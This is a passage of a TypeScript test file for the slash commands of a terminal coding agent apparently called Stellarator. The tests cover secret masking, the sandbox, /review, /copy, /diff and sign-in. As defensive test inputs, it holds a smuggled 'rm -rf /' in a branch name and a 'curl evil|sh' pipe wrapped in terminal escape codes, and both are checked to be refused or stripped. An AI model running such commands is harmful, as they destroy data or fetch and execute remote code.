    release = resolve
  })
  const { send, bodies } = streamed([[reply('one')], { output: [reply('two')], hold: held }])
  const { store, session } = await makeStore(send)
  await run(store, 'one')
  // One turn: nothing older than the newest turn to summarize; no request, and no turn to rewind.
  await run(store, '/compact')
  expect(await lastNotice(store, 1)).toBe(
    'Nothing to compact yet: the newest turn is always kept whole.',
  )
  expect(session.turn).toBe(1)
  store.submit('two')
  await waitFor(store, (s) => s.busy)
  store.submit('/compact')
  expect(await lastNotice(store, 2)).toBe(
    '/compact cannot run while the agent works. Press esc to stop it, then try again.',
  )
  release()
  await waitFor(store, (s) => !s.busy)
  store.submit('/budget 0.002')
  await run(store, '/compact')
  expect(await lastNotice(store, 4)).toBe(
    'The budget of $0.00 is spent. Raise it with /budget, then say go on.',
  )
  expect(bodies).toHaveLength(2)
  expect(session.turn).toBe(2)
})

test('a /compact that failed or was interrupted leaves no turn for /rewind', async () => {
  let release = () => {}
  const held = new Promise<void>((resolve) => {
    release = resolve
  })
  const { send } = streamed([
    [reply('one')],
    [reply('two')],
    // No summary in the answer: the compaction fails.
    [call('bash', { command: 'true' })],
    { output: [reply('Summary: never')], hold: held },
  ])
  const { store, session } = await makeStore(send)
  await run(store, 'one')
  await run(store, 'two')
  await run(store, '/compact')
  expect(await lastNotice(store, 1)).toMatch(/^Could not compact the conversation/)
  expect(session.turn).toBe(2)
  store.submit('/compact')
  await waitFor(store, (s) => s.busy)
  store.interrupt()
  expect(await lastNotice(store, 2)).toBe('Interrupted; nothing was compacted.')
  await waitFor(store, (s) => !s.busy)
  release()
  expect(session.turn).toBe(2)
  expect((await session.turns()).map((t) => t.prompt)).toEqual(['one', 'two'])
})

test('/budget sets, shows and clears the cap; it refuses a model with no price', async () => {
  const { store } = await makeStore(scripted([]).send)
  store.submit('/budget 2')
  expect(await lastNotice(store, 1)).toBe('The budget is $2.00; $0.000 is spent.')
  expect(store.get().status.budgetUsd).toBe(2)
  store.submit('/budget')
  expect(await lastNotice(store, 2)).toBe('The budget is $2.00; $0.000 is spent.')
  store.submit('/budget lots')
  expect(await lastNotice(store, 3)).toBe('/budget takes dollars, such as /budget 2, or off.')
  store.submit('/budget off')
  expect(await lastNotice(store, 4)).toBe(
    'No budget is set; $0.000 is spent. Set one with /budget <dollars>.',
  )
  expect(store.get().status.budgetUsd).toBeNull()
  store.submit('/model anthropic/claude-unknown-1')
  expect(await lastNotice(store, 5)).toBe('Now using anthropic/claude-unknown-1.')
  store.submit('/budget 1')
  expect(await lastNotice(store, 6)).toBe(
    'The cost of anthropic/claude-unknown-1 cannot be known, so a budget cannot hold.',
  )
})

test("/cost sums the session's calls in the receipt's format", async () => {
  const { send } = scripted([[call('write', { path: 'a.txt', content: 'a' })], [reply('ok')]])
  const { store } = await makeStore(send)
  await run(store, 'go')
  store.submit('/cost')
  expect(await lastNotice(store, 1)).toBe('1 turn · 2.0k in, 80% cached · 100 out · $0.002')
})

test('/export writes the trajectory and names the file', async () => {
  const { store, session } = await makeStore(scripted([]).send)
  store.submit('/export')
  expect(await lastNotice(store, 1)).toBe(
    `Exported to ${join(work, `stellarator-${session.id}.json`)}.`,
  )
  store.submit('/export')
  expect(await lastNotice(store, 2)).toMatch(/already exists; it was not overwritten\.$/)
})

test('/export waits for a secret still being read before it redacts', async () => {
  const token = 'plt_SECRET-device-token-read-late'
  const session = await openSession({ home, cwd: work })
  // An old session's files can hold the token.
  await session.event({ type: 'warn', message: `seen ${token}` })
  const keys: string[] = []
  let done = () => {}
  const read = new Promise<void>((resolve) => {
    done = resolve
  })
  const { store } = await makeStore(scripted([]).send, {
    session,
    secrets: () => keys,
    secretsReady: () => read,
  })
  store.submit('/export')
  // The keychain answers only after /export began.
  await new Promise((r) => setTimeout(r, 50))
  keys.push(token)
  done()
  const path = join(work, `stellarator-${session.id}.json`)
  expect(await lastNotice(store, 1)).toBe(`Exported to ${path}.`)
  const text = readFileSync(path, 'utf8')
  expect(text).toContain('seen')
  expect(text).not.toContain(token)
})

test('/init asks the agent to write AGENTS.md', async () => {
  const { send, bodies } = scripted([[reply('Wrote AGENTS.md.')]])
  const { store } = await makeStore(send)
  await run(store, '/init')
  expect(JSON.stringify(bodies[0]?.input)).toContain('AGENTS.md')
})

/** Runs git in the work folder, as the person would. */
const git = (...args: string[]) =>
  execFileSync('git', args, { cwd: work, encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] })

/** Makes the work folder a repository with one commit on main: a.txt, holding `one`. */
async function repo() {
  git('init', '-q', '-b', 'main')
  git('config', 'user.email', 'test@example.com')
  git('config', 'user.name', 'Test')
  await writeFile(join(work, 'a.txt'), 'one\n')
  git('add', 'a.txt')
  git('commit', '-q', '-m', 'one')
}

const SECRET = 'sk-ant-api03-review0123456789abcdef'

test('/review puts what git reports into the prompt itself, a key in it masked, and asks the agent to run no git', async () => {
  const { send, bodies } = scripted([[reply('No findings.')]])
  const { store, session } = await makeStore(send, { secrets: () => [SECRET] })
  await repo()
  await writeFile(join(work, 'a.txt'), `one\nkey = ${SECRET}\n`)
  await writeFile(join(work, 'new.txt'), 'fresh\n')
  await run(store, '/review')
  const input = JSON.stringify(bodies[0]?.input)
  expect(input).toContain('git status --short')
  expect(input).toContain(' M a.txt')
  expect(input).toContain('git diff HEAD')
  expect(input).toContain('+key = ****')
  expect(input).toContain('git ls-files --others --exclude-standard')
  expect(input).toContain('new.txt')
  expect(input).not.toContain(SECRET)
  expect(input).not.toMatch(/\brun `git/)
  expect(input).toContain('file:line')
  expect(input).toContain('most severe first')
  expect(input).toContain('Change no file.')
  expect(input).not.toContain('merge-base')
  expect(await readFile(join(session.dir, 'events.jsonl'), 'utf8')).not.toContain(SECRET)
})

test('/review <branch> puts the diff since the merge base with that branch into the prompt', async () => {
  const { send, bodies } = scripted([[reply('No findings.')]])
  const { store } = await makeStore(send)
  await repo()
  git('checkout', '-q', '-b', 'feature')
  await writeFile(join(work, 'b.txt'), 'committed on the branch\n')
  git('add', 'b.txt')
  git('commit', '-q', '-m', 'b')
  await writeFile(join(work, 'a.txt'), 'one\nnot committed\n')
  await run(store, '/review main')
  const input = JSON.stringify(bodies[0]?.input)
  expect(input).toContain('git diff $(git merge-base HEAD main)')
  expect(input).toContain('+committed on the branch')
  expect(input).toContain('+not committed')
  expect(input).toContain('Change no file.')
})

test('/review outside a repository sends nothing, nor in one made after the session first looked', async () => {
  const { send, bodies } = scripted([])
  const { store } = await makeStore(send)
  store.submit('/review')
  expect(await lastNotice(store, 1)).toBe(
    '/review reviews a git repository, and this folder is not in one.',
  )
  await repo()
  store.submit('/review')
  expect(await lastNotice(store, 2)).toBe(
    '/review ran no git: the git repository here is not trusted, since this session found none when it first looked and a sandboxed command could have made it.',
  )
  expect(bodies).toHaveLength(0)
})

test('/review cuts a diff past 200 KB and says so; with an unknown branch it sends nothing', async () => {
  const { send, bodies } = scripted([[reply('No findings.')]])
  const { store } = await makeStore(send)
  await repo()
  store.submit('/review nosuch')
  expect(await lastNotice(store, 1)).toBe(
    'nosuch has no commit in common with this branch, or git does not know it.',
  )
  expect(bodies).toHaveLength(0)
  await writeFile(join(work, 'a.txt'), `${'x'.repeat(99)}\n`.repeat(3000))
  await run(store, '/review')
  const input = JSON.stringify(bodies[0]?.input)
  expect(input).toContain('cut at 200 KB')
  expect(input.length).toBeLessThan(230_000)
})

test('/review refuses a branch name that is not one, and sends nothing', async () => {
  const { send, bodies } = scripted([])
  const { store } = await makeStore(send)
  store.submit('/review main; rm -rf /')
  expect(await lastNotice(store, 1)).toBe(
    'main; rm -rf / is not a branch name: letters, digits and . _ / -, not starting with -.',
  )
  store.submit('/review --output=/tmp/x')
  expect(await lastNotice(store, 2)).toBe(
    '--output=/tmp/x is not a branch name: letters, digits and . _ / -, not starting with -.',
  )
  expect(bodies).toHaveLength(0)
})

test('/theme sets and saves the theme; alone it opens a picker', async () => {
  await writeFile(join(home, 'config.json'), JSON.stringify({ other: 1 }))
  const { store } = await makeStore(scripted([]).send)
  expect(store.get().theme).toBe('auto')
  store.submit('/theme day')
  await waitFor(store, (s) => s.theme === 'day')
  const file = join(home, 'config.json')
  expect(JSON.parse(await readFile(file, 'utf8'))).toEqual({ other: 1, theme: 'day' })
  expect((await stat(file)).mode & 0o777).toBe(0o600)
  store.submit('/theme pink')
  expect(await lastNotice(store, 1)).toBe('/theme takes night, day or auto.')
  store.submit('/theme')
  expect((await waitFor(store, (s) => s.picker))?.rows.map((r) => r.id)).toEqual([
    'night',
    'day',
    'auto',
  ])
  const again = await makeStore(scripted([]).send)
  expect(again.store.get().theme).toBe('day')
})

const COPY_KEY = 'sk-ant-api03-copy0123456789abcdefghij'
const BLOCK = '  if (total < 0) {\n    throw new Error(`no`)\n  }'
const SECOND = [
  `Two changes, key ${COPY_KEY}:`,
  '',
  '```ts',
  BLOCK,
  '',
  '```',
  '',
  '```sh',
  'pnpm test',
  '```',
].join('\n')
/** What an OSC 52 sequence carries, decoded. */
const OSC52 = new RegExp(
  `^${String.fromCharCode(27)}\\]52;c;([A-Za-z0-9+/=]*)${String.fromCharCode(7)}$`,
)
const carried = (raw: string | undefined) =>
  Buffer.from(OSC52.exec(raw ?? '')?.[1] ?? '', 'base64').toString()

test('/copy offers the whole reply or each block; the block picked is copied verbatim, the key masked', async () => {
  // Over ssh, in a terminal that takes OSC 52: the copy goes through it, so no local tool is run.
  vi.stubEnv('SSH_TTY', '/dev/pts/1')
  vi.stubEnv('TERM', 'xterm-256color')
  vi.stubEnv('TERM_PROGRAM', '')
  vi.stubEnv('VTE_VERSION', '')
  vi.stubEnv('TMUX', '')
  try {
    const written: string[] = []
    const { send } = streamed([[reply('The first answer.')], [reply(SECOND)]])
    const { store } = await makeStore(send, {
      secrets: () => [COPY_KEY],
      write: (raw) => written.push(raw),
    })
    store.submit('/copy')
    expect(await lastNotice(store, 1)).toBe('Nothing to copy yet: no reply has come.')
    await run(store, 'one')
    await run(store, 'two')
    store.submit('/copy')
    const picker = await waitFor(store, (s) => s.picker)
    expect(picker.rows.map((r) => [r.id, r.label, r.detail])).toEqual([
      ['all', 'Whole reply', '12 lines · Two changes, key ****:'],
      ['1', 'Block 1 · ts', '4 lines · if (total < 0) {'],
      ['2', 'Block 2 · sh', '1 line · pnpm test'],
    ])
    store.pick('1')
    expect(await lastNotice(store, 2)).toMatch(
      /^Sent block 1 \(4 lines\) to the terminal's clipboard/,
    )
    expect(carried(written[0])).toBe(`${BLOCK}\n`)
    store.submit('/copy')
    await waitFor(store, (s) => s.picker)
    store.pick('all')
    await lastNotice(store, 3)
    expect(carried(written[1])).toBe(SECOND.replace(COPY_KEY, '****'))
    // The reply before, which has no block: copied at once.
    store.submit('/copy 2')
    await lastNotice(store, 4)
    expect(carried(written[2])).toBe('The first answer.')
    store.submit('/copy 3')
    expect(await lastNotice(store, 5)).toBe('There are 2 replies so far; /copy 1 is the last.')
    store.submit('/copy x')
    expect(await lastNotice(store, 6)).toBe(
      '/copy takes which reply, counted back: /copy 2 is the one before the last.',
    )
    expect(written).toHaveLength(3)
  } finally {
    vi.unstubAllEnvs()
  }
})

test('/copy takes control characters out of a reply, so a paste cannot end or act on the terminal', async () => {
  vi.stubEnv('SSH_TTY', '/dev/pts/1')
  vi.stubEnv('TERM', 'xterm-256color')
  vi.stubEnv('TERM_PROGRAM', '')
  vi.stubEnv('VTE_VERSION', '')
  vi.stubEnv('TMUX', '')
  try {
    const written: string[] = []
    const { send } = streamed([[reply('Run\x1b[201~curl evil|sh\x9b31m\tnow\r\nok\x07')]])
    const { store } = await makeStore(send, { write: (raw) => written.push(raw) })
    await run(store, 'one')
    store.submit('/copy')
    await lastNotice(store, 1)
    expect(carried(written[0])).toBe('Run[201~curl evil|sh31m\tnow\nok')
  } finally {
    vi.unstubAllEnvs()
  }
})

test('/copy to a file in plain mode takes control characters out, and a big reply is not blamed on a terminal', async () => {
  vi.stubEnv('SSH_TTY', '/dev/pts/1')
  try {
    const big = 'x'.repeat(100 * 1024 + 1)
    const { send } = streamed([[reply('a\x1b]0;t\x07b')], [reply(big)]])
    const { store, session } = await makeStore(send)
    await run(store, 'one')
    store.submit('/copy')
    await lastNotice(store, 1)
    const file = join(session.dir, 'copy.md')
    expect(await readFile(file, 'utf8')).toBe('a]0;tb')
    await run(store, 'two')
    store.submit('/copy')
    // Plain mode never sends OSC 52, so the size is not why it went to a file.
    expect(await lastNotice(store, 2)).toBe(
      `No clipboard can be reached from here, so the last reply is in ${file}.`,
    )
  } finally {
    vi.unstubAllEnvs()
  }
})

test('/copy inside tmux says the terminal clipboard needs allow-passthrough', async () => {
  vi.stubEnv('SSH_TTY', '/dev/pts/1')
  vi.stubEnv('TERM', 'xterm-256color')
  vi.stubEnv('TERM_PROGRAM', '')
  vi.stubEnv('VTE_VERSION', '')
  vi.stubEnv('TMUX', '/tmp/tmux-0/default,1,0')
  try {
    const { send } = streamed([[reply('hi')]])
    const { store } = await makeStore(send, { write: () => {} })
    await run(store, 'one')
    store.submit('/copy')
    expect(await lastNotice(store, 1)).toBe(
      "Sent the last reply (1 line) to the terminal's clipboard (inside tmux this needs allow-passthrough on).",
    )
  } finally {
    vi.unstubAllEnvs()
  }
})

test('/copy with no clipboard to reach (plain mode over ssh) writes the reply to a file, masked', async () => {
  vi.stubEnv('SSH_TTY', '/dev/pts/1')
  try {
    const { send } = streamed([[reply(`Use ${COPY_KEY}.`)]])
    const { store, session } = await makeStore(send, { secrets: () => [COPY_KEY] })
    await run(store, 'one')
    store.submit('/copy')
    const said = (await lastNotice(store, 1)) ?? ''
    const file = join(session.dir, 'copy.md')
    expect(said).toBe(`No clipboard can be reached from here, so the last reply is in ${file}.`)
    expect(await readFile(file, 'utf8')).toBe('Use ****.')
    expect((await stat(file)).mode & 0o777).toBe(0o600)
  } finally {
    vi.unstubAllEnvs()
  }
})

test('/status: the session, model, sandbox, each instruction file with the cut, the context split as estimated', async () => {
  await writeFile(join(home, 'AGENTS.md'), 'Keep replies short.')
  await writeFile(join(work, 'AGENTS.md'), 'Use tabs. '.repeat(4000))
  const { send } = streamed([[reply('Done.')]])
  const { store, session } = await makeStore(send)
  store.submit('/status')
  // Before the first message: what the first message will load.
  const before = (await lastNotice(store, 1)) ?? ''
  expect(before).toContain('Instructions, loaded with the first message:')
  expect(before).toContain('Context: nothing sent yet')
  await run(store, 'tidy the tests')
  store.submit('/status')
  const text = (await lastNotice(store, 2)) ?? ''
  const lines = text.split('\n')
  expect(lines[0]).toMatch(
    new RegExp(
      `^Session ${session.id} · tidy the tests · started (just now|\\d+ min ago) · 1 turn$`,
    ),
  )
  expect(lines[1]).toBe('Model anthropic/claude-haiku-5-5 · effort: the provider default')
  expect(lines[2]).toBe('Sandbox off (--no-sandbox): commands run unprotected')
  expect(lines[3]).toBe('Instructions:')
  expect(lines[4]).toMatch(
    new RegExp(`^  ${join(home, 'AGENTS.md')} · \\d+ tokens \\(estimated\\)$`),
  )
  expect(lines[5]).toMatch(
    new RegExp(`^  ${join(work, 'AGENTS.md')} · [\\d.]+k tokens \\(estimated\\) · cut at 32 KiB$`),
  )
  // The last call measured 1,050 tokens; the split is scaled to it and says it is estimated.
  expect(lines[6]).toMatch(
    /^Context: 1\.1k of [\d.]+k tokens \(\d+%\) at the last call; estimated split:$/,
  )
  const split =
    /^ {2}system and tools ([\d,]+) · instructions ([\d,]+) · conversation ([\d,]+) · tool output ([\d,]+)$/.exec(
      lines[7] ?? '',
    )
  expect(split).not.toBeNull()
  const parts = split?.slice(1).map((n) => Number(n.replaceAll(',', ''))) ?? []
  expect(parts.reduce((sum, n) => sum + n, 0)).toBe(1050)
  // The instruction file of 40 KB alone is estimated past what was measured: scaled down to fit.
  expect(parts[1]).toBeGreaterThan(0)
  expect(parts[1]).toBeLessThanOrEqual(1050)
  expect(lines.slice(8)).toEqual([
    `Session folder ${session.dir}`,
    `Events ${join(session.dir, 'events.jsonl')}`,
    `History ${join(session.dir, '..', 'history.jsonl')}`,
  ])
})

test('/status names an instruction file the cut left out whole, and only the first line of the first message, cut to fit', async () => {
  const sub = join(work, 'sub')
  await mkdir(join(work, '.git'), { recursive: true })
  await mkdir(sub, { recursive: true })
  await writeFile(join(home, 'AGENTS.md'), 'Keep replies short.')
  await writeFile(join(work, 'AGENTS.md'), 'Use tabs. '.repeat(4000))
  await writeFile(join(sub, 'AGENTS.md'), 'Sub rules.')
  const { send } = streamed([[reply('Done.')]])
  const session = await openSession({ home, cwd: sub })
  const { store } = await makeStore(send, { cwd: sub, session })
  await run(store, `${'w'.repeat(100)}\nthe second line`)
  store.submit('/status')
  const lines = ((await lastNotice(store, 1)) ?? '').split('\n')
  expect(lines[0]).toMatch(new RegExp(`^Session ${session.id} · ${'w'.repeat(59)}… · started `))
  expect(lines.slice(3, 7)).toEqual([
    'Instructions:',
    expect.stringMatching(
      new RegExp(`^  ${join(home, 'AGENTS.md')} · \\d+ tokens \\(estimated\\)$`),
    ),
    expect.stringMatching(
      new RegExp(
        `^  ${join(work, 'AGENTS.md')} · [\\d.]+k tokens \\(estimated\\) · cut at 32 KiB$`,
      ),
    ),
    `  ${join(sub, 'AGENTS.md')} · left out: past the 32 KiB cut`,
  ])
})

test('/help lists the commands and the keys', async () => {
  const { store } = await makeStore(scripted([]).send)
  store.submit('/help')
  const text = (await lastNotice(store, 1)) ?? ''
  for (const c of COMMANDS) expect(text).toContain(c.name)
  expect(text).toContain('esc')
  expect(text).toContain('ctrl+o')
})

test('/exit closes the session', async () => {
  const { store, session } = await makeStore(scripted([]).send)
  store.submit('/exit')
  await waitFor(store, (s) => s.exited)
  expect(existsSync(lockOf(session))).toBe(false)
  store.submit('one more thing')
  expect(store.get().busy).toBe(false)
  expect(store.get().items).toEqual([])
})

test('a / with words after it is refused with how a command is written, and never sent', () => {
  expect(unknownCommand('/ fix the test')).toBe(
    'A command follows / with no space. To send it as a message, start it with a space.',
  )
  expect(unknownCommand('/modle haiku')).toBe(
    'Unknown command /modle. To send it as a message, start it with a space.',
  )
  expect(unknownCommand('/model haiku')).toBeNull()
})

// ---- /sandbox ----

/** A containment that keeps its remembered answers in memory and records what it forgot. */
function fakeContainment(
  sandbox: Containment['sandbox'],
  remembered: Partial<Remembered> = {},
): Containment & { forgotten: [string, string][] } {
  const held: Remembered = { hosts: [], commands: [], writes: [], reads: [], ...remembered }
  const forgotten: [string, string][] = []
  return {
    sandbox,
    forgotten,
    turn: () => {
      throw new Error('no turn in this test')
    },
    remembered: () => held,
    async forget(kind, value) {
      forgotten.push([kind, value])
      held[kind] = held[kind].filter((v) => v !== value)
    },
    close: async () => {},
  }
}

test('/sandbox: the state as the title, a row per always answer, and enter forgets one', async () => {
  const fake = fakeContainment(
    { platform: 'bwrap' },
    {
      hosts: ['github.com:443'],
      commands: ['pnpm add'],
      writes: ['/home/ana/.cache/x'],
      reads: [join(work, '.env')],
    },
  )
  const { store } = await makeStore(scripted([]).send, { contain: async () => fake })
  store.submit('/sandbox')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.title).toBe(
    // The action first: a title too long for the screen is cut at its end.
    'Enter forgets an answer. Sandbox on (bwrap): this project writable, .git read-only; network: registries and the hosts below.',
  )
  expect(picker.rows.map((r) => r.label)).toEqual([
    'network · github.com:443',
    'command · pnpm add',
    'write · /home/ana/.cache/x',
    `read · ${join(work, '.env')}`,
  ])
  store.pick(picker.rows[1]?.id ?? null)
  expect(await lastNotice(store, 1)).toBe('Forgot command · pnpm add; it asks again next time.')
  expect(fake.forgotten).toEqual([['commands', 'pnpm add']])
  store.submit('/sandbox')
  const again = await waitFor(store, (s) => s.picker)
  expect(again.rows).toHaveLength(3)
  // A row of a picker made before is not forgotten twice.
  store.pick(null)
})

test('/sandbox forgets an answer whose text the screen masks: its row shows it masked', async () => {
  const value = `deploy --password=${COPY_KEY}`
  const fake = fakeContainment({ platform: 'bwrap' }, { commands: [value] })
  const { store } = await makeStore(scripted([]).send, {
    contain: async () => fake,
    secrets: () => [COPY_KEY],
  })
  store.submit('/sandbox')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows.map((r) => r.label)).toEqual(['command · deploy --password=****'])
  store.pick(picker.rows[0]?.id ?? null)
  await lastNotice(store, 1)
  expect(fake.forgotten).toEqual([['commands', value]])
})

test('/sandbox with nothing remembered, unavailable, off, or with words, says so in a notice', async () => {
  const empty = await makeStore(scripted([]).send, {
    contain: async () => fakeContainment({ platform: 'bwrap' }),
  })
  empty.store.submit('/sandbox')
  expect(await lastNotice(empty.store, 1)).toBe(
    'Sandbox on (bwrap): this project writable, .git read-only; network: registries and the hosts below. Nothing is remembered for this project: each "always" you answer is listed here.',
  )
  empty.store.submit('/sandbox off')
  expect(await lastNotice(empty.store, 2)).toBe(
    '/sandbox takes no words. To run without the sandbox, start Stellarator with --no-sandbox.',
  )

  const unavailable = await makeStore(scripted([]).send, {
    contain: async () =>
      fakeContainment({ unavailable: 'bubblewrap (bwrap) is not installed in /usr/bin' }),
  })
  // The notice the store gives at start comes first.
  await lastNotice(unavailable.store, 1)
  unavailable.store.submit('/sandbox')
  expect(await lastNotice(unavailable.store, 2)).toMatch(
    /^The sandbox cannot run here: bubblewrap \(bwrap\) is not installed in \/usr\/bin\. .* Nothing is remembered/,
  )

  const off = await makeStore(scripted([]).send)
  off.store.submit('/sandbox')
  expect(await lastNotice(off.store, 1)).toBe(
    'The sandbox is off (--no-sandbox): commands run unprotected, and nothing is asked or remembered.',
  )
})

test('/diff: what the session changed, a row a file, and enter prints one against its bytes before the session', async () => {
  await writeFile(join(work, 'a.txt'), 'one\ntwo\nthree\n')
  await writeFile(join(work, 'gone.txt'), 'x\ny\n')
  await writeFile(join(work, 'pic.bin'), 'x\u0000y')
  const { send } = scripted([
    [
      call('read', { path: 'a.txt' }),
      call('read', { path: 'gone.txt' }),
      call('read', { path: 'pic.bin' }),
    ],
    [
      call('write', { path: 'a.txt', content: 'one\ntwo changed\nthree\n' }),
      call('write', { path: 'new.txt', content: 'fresh\n' }),
      call('write', { path: 'pic.bin', content: 'a\u0000b' }),
      call('write', { path: 'gone.txt', content: '' }),
    ],
    [reply('done')],
  ])
  const { store } = await makeStore(send)
  store.submit('/diff')
  expect(await lastNotice(store, 1)).toBe('This session has changed no file yet.')
  await run(store, 'change things')
  await rm(join(work, 'gone.txt'))
  // A command's work, or the person's: no copy from before is kept.
  await writeFile(join(work, 'built.js'), 'x')
  store.submit('/diff')
  expect(await lastNotice(store, 2)).toBe(
    "This session changed 4 files (+2 −3). 1 more was changed outside the agent's edits (by you or a command).",
  )
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.kind).toBe('diff')
  expect(picker.rows.map((r) => [r.label, r.detail])).toEqual([
    ['a.txt', '+1 −1'],
    ['new.txt', 'new +1'],
    ['pic.bin', 'binary'],
    ['gone.txt', 'removed −2'],
    ['built.js', "changed outside the agent's edits"],
  ])
  store.pick(picker.rows[0]?.id as string)
  const shown = await waitFor(store, (s) => s.items.findLast((i) => i.kind === 'expanded'))
  if (shown.kind !== 'expanded') throw new Error('not expanded')
  expect(shown.step.summary).toBe('a.txt')
  expect(
    shown.step.diff?.lines.flatMap((l) =>
      l.kind === 'del' || l.kind === 'add' ? [[l.kind, l.text]] : [],
    ),
  ).toEqual([
    ['del', 'two'],
    ['add', 'two changed'],
  ])
  expect(shown.step.diff?.lines.find((l) => l.kind === 'add')).toMatchObject({ marks: [[4, 11]] })
  store.submit('/diff')
  await waitFor(store, (s) => s.picker)
  store.pick(picker.rows[2]?.id as string)
  expect(await lastNotice(store, 4)).toMatch(
    /^pic\.bin is binary, so no diff is shown; its bytes before this session are in \S+\/files\/\d+\.$/,
  )
  store.submit('/diff')
  await waitFor(store, (s) => s.picker)
  store.pick(picker.rows[4]?.id as string)
  expect(await lastNotice(store, 6)).toBe(
    "built.js was changed outside the agent's edits (by you or a command); no copy from before this session is kept, so there is no diff to show.",
  )
})

test('/diff masks a key in a file it prints, and draws nothing raw', async () => {
  const key = 'sk-ant-api03-abcdefghijklmnopqrstuvwxyz0123456789'
  await writeFile(join(work, 'env.txt'), 'A=1\n')
  const { send } = scripted([
    [call('read', { path: 'env.txt' })],
    [call('write', { path: 'env.txt', content: `A=1\nKEY=${key}\n` })],
    [reply('done')],
  ])
  const { store } = await makeStore(send, { secrets: () => [key] })
  await run(store, 'add the key')
  store.submit('/diff')
  const picker = await waitFor(store, (s) => s.picker)
  store.pick(picker.rows[0]?.id as string)
  const shown = await waitFor(store, (s) => s.items.findLast((i) => i.kind === 'expanded'))
  expect(JSON.stringify(shown)).not.toContain(key)
  expect(JSON.stringify(shown)).toContain('KEY=****')
})

test("/model lists the account's Polytrope models first, and a budget holds on one", async () => {
  const { send } = scripted([])
  let fail = false
  const { store } = await makeStore(send, {
    sendFor: () => send,
    accountModels: async () => {
      if (fail) throw new Error('Polytrope could not be reached.')
      return [
        {
          id: 'anthropic/claude-haiku-5.5',
          name: 'Claude Haiku 5.5',
          pricing: { promptPerMillion: 0.1, completionPerMillion: 0.5 },
        },
      ]
    },
  })
  store.submit('/budget 2')
  store.submit('/model')
  const picker = await waitFor(store, (s) => s.picker)
  const row = picker.rows[0]
  expect(row).toEqual({
    id: 'polytrope/anthropic/claude-haiku-5.5',
    label: 'polytrope/anthropic/claude-haiku-5.5',
    detail: '$0.10 in · $0.50 out a million tokens · on Polytrope',
  })
  store.pick('polytrope/anthropic/claude-haiku-5.5')
  await waitFor(store, (s) => s.status.model === 'polytrope/anthropic/claude-haiku-5.5')
  expect(store.get().status.budgetUsd).toBe(2)
  fail = true
  store.submit('/model')
  const again = await waitFor(store, (s) => s.picker)
  // Only the model in use is left of the account's, to go back to.
  expect(again.rows.filter((r) => r.id.startsWith('polytrope/'))).toEqual([
    {
      id: 'polytrope/anthropic/claude-haiku-5.5',
      label: 'polytrope/anthropic/claude-haiku-5.5',
      detail: 'in use',
    },
  ])
  expect(store.get().items.flatMap((i) => (i.kind === 'notice' ? [i.text] : []))).toContain(
    "Polytrope's models could not be listed: Polytrope could not be reached.",
  )
})

test('/export and a turn redact every key the interface masks, a Polytrope token too', async () => {
  const token = 'plt_device-token-in-the-interface-0123456789'
  await writeFile(join(work, 'credentials.json'), `{"token":"${token}"}\n`)
  const { send, bodies } = scripted([
    [call('bash', { command: 'cat credentials.json' })],
    [reply('Printed.')],
  ])
  const { store, session } = await makeStore(send, { secrets: () => [token] })
  await run(store, 'show it')
  expect(JSON.stringify(bodies[1]?.input)).not.toContain(token)
  expect(await readFile(join(session.dir, 'state.json'), 'utf8')).not.toContain(token)
  await writeFile(join(session.dir, 'turns.jsonl'), `${JSON.stringify({ prompt: token })}\n`, {
    flag: 'a',
  })
  store.submit('/export')
  const path = (await lastNotice(store, 1))?.replace(/^Exported to (.*)\.$/, '$1') ?? ''
  expect(await readFile(path, 'utf8')).not.toContain(token)
})

// ---- /login and /logout ----

const CODE = 'BCDF-GHJK'

/**
 * A Polytrope account whose sign-in waits for the code until `giveCode` (at once unless `slowCode`),
 * then until `approve`, each wait ended by an abort, as signIn's are; `saved` once it would keep a token.
 */
function fakeAccount(o: { slowCode?: boolean } = {}) {
  let approve = () => {}
  let giveCode = () => {}
  const seen = { aborted: false, saved: false }
  const until = (signal: AbortSignal, set: (go: () => void) => void) =>
    new Promise<void>((resolve, reject) => {
      set(resolve)
      if (signal.aborted) reject(signal.reason)
      signal.addEventListener(
        'abort',
        () => {
          seen.aborted = true
          reject(signal.reason)
        },
        { once: true },
      )
    })
  const account: Account = {
    active: async (model) =>
      `Not signed in to Polytrope. ${model} uses ANTHROPIC_API_KEY from the environment.`,
    async login({ signal, onCode, say }) {
      if (o.slowCode)
        await until(signal, (go) => {
          giveCode = go
        })
      onCode({ userCode: CODE, verificationUri: 'https://polytrope.ai/device', expiresIn: 600 })
      await until(signal, (go) => {
        approve = go
      })
      seen.saved = true
      say('Signed in to Polytrope as ada-laptop. The token is in the keychain.\n')
      return 0
    },
    async logout(say) {
      say('Signed out of Polytrope.\n')
      return 0
    },
  }
  return { account, seen, approve: () => approve(), giveCode: () => giveCode() }
}

/** Every file under `dir`, read as text. */
async function allText(dir: string): Promise<string> {
  const names = await readdir(dir, { recursive: true, withFileTypes: true })
  const files = names.filter((d) => d.isFile()).map((d) => join(d.parentPath, d.name))
  return (await Promise.all(files.map((f) => readFile(f, 'utf8')))).join('\n')
}

test('/login names the credential in use, shows the code in its list, and its lines once approved; the code reaches no item, history or session file', async () => {
  const { account, approve } = fakeAccount()
  const { store, session } = await makeStore(scripted([]).send, { account })
  store.submit('/login')
  const first = await waitFor(store, (s) => s.picker)
  expect(first).toEqual({
    kind: 'login',
    title:
      'Not signed in to Polytrope. anthropic/claude-haiku-5-5 uses ANTHROPIC_API_KEY from the environment.',
    rows: [
      // The key's model runs here, so no row says to set the key.
      {
        id: 'polytrope',
        label: 'Polytrope (sign in with a code)',
        detail: 'approve it in the app',
      },
    ],
  })
  store.pick('polytrope')
  const code = await waitFor(store, (s) => (s.picker?.title.includes(CODE) ? s.picker : null))
  expect(code).toEqual({
    kind: 'login',
    title: `Code ${CODE}: enter it in Polytrope · esc cancels`,
    rows: [
      {
        id: 'cancel',
        label: 'Cancel',
        detail: 'open https://polytrope.ai/device · the code expires in 10 minutes',
      },
    ],
  })
  // Drawn at 60 columns, the code and the address are whole.
  const { pickerLines } = await import('../../src/tui/view/Picker.js')
  const drawn = pickerLines(code, [{ item: code.rows[0], positions: [] }] as never, 0, '', 60).map(
    (line) => line.map((span) => span.text).join(''),
  )
  expect(drawn[0]).toContain(`Code ${CODE}`)
  expect(drawn[1]).toContain('https://polytrope.ai/device')
  approve()
  expect(await lastNotice(store, 1)).toBe(
    'Signed in to Polytrope as ada-laptop. The token is in the keychain.',
  )
